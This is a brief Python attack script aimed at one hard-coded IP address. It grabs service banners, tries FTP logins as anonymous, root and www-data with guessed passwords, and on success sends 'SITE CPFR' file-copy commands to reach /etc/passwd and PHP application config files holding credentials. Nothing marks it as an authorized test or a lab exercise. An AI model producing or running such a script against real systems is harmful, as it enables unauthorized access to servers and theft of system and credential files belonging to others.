import socket, time, ftplib, sys
H="57.128.124.17"
def banner(p):
    t=time.time()
    try:
        s=socket.create_connection((H,p),12); s.settimeout(6)
        try: b=s.recv(300)
        except Exception as e: b=b"nobanner:"+str(e).encode()
        s.close()
        return (p,"OPEN",round(time.time()-t,1),repr(b[:200]))
    except Exception as e:
        return (p,"FAIL",round(time.time()-t,1),str(e))
print("== banners ==")
for p in (21,22,80,2121,443):
    print(banner(p))
print("== ftp auth probes ==")
for port in (21,2121):
    for user,pw in (("anonymous","a@b.c"),("root","Zz9probeXX"),("www-data","Zz9probeXX")):
        try:
            f=ftplib.FTP(); f.connect(H,port,timeout=12)
            try: r=f.login(user,pw)
            except Exception as e: r="LOGIN_ERR:"+str(e); print("FTP",port,user,"->",r); f.close(); continue
            print("FTP",port,user,"OK",r)
            try: print("  NLST",f.nlst()[:15])
            except Exception as e: print("  NLST ERR",e)
            for src in ("/etc/passwd","/app/config/parameters.php","/var/www/html/app/config/parameters.php"):
                try: print("  CPFR",src,f.sendcmd("SITE CPFR "+src))
                except Exception as e: print("  CPFR",src,"ERR",e)
            f.close()
        except Exception as e:
            print("FTP",port,user,"CONN_FAIL",e)
print("== end ==")
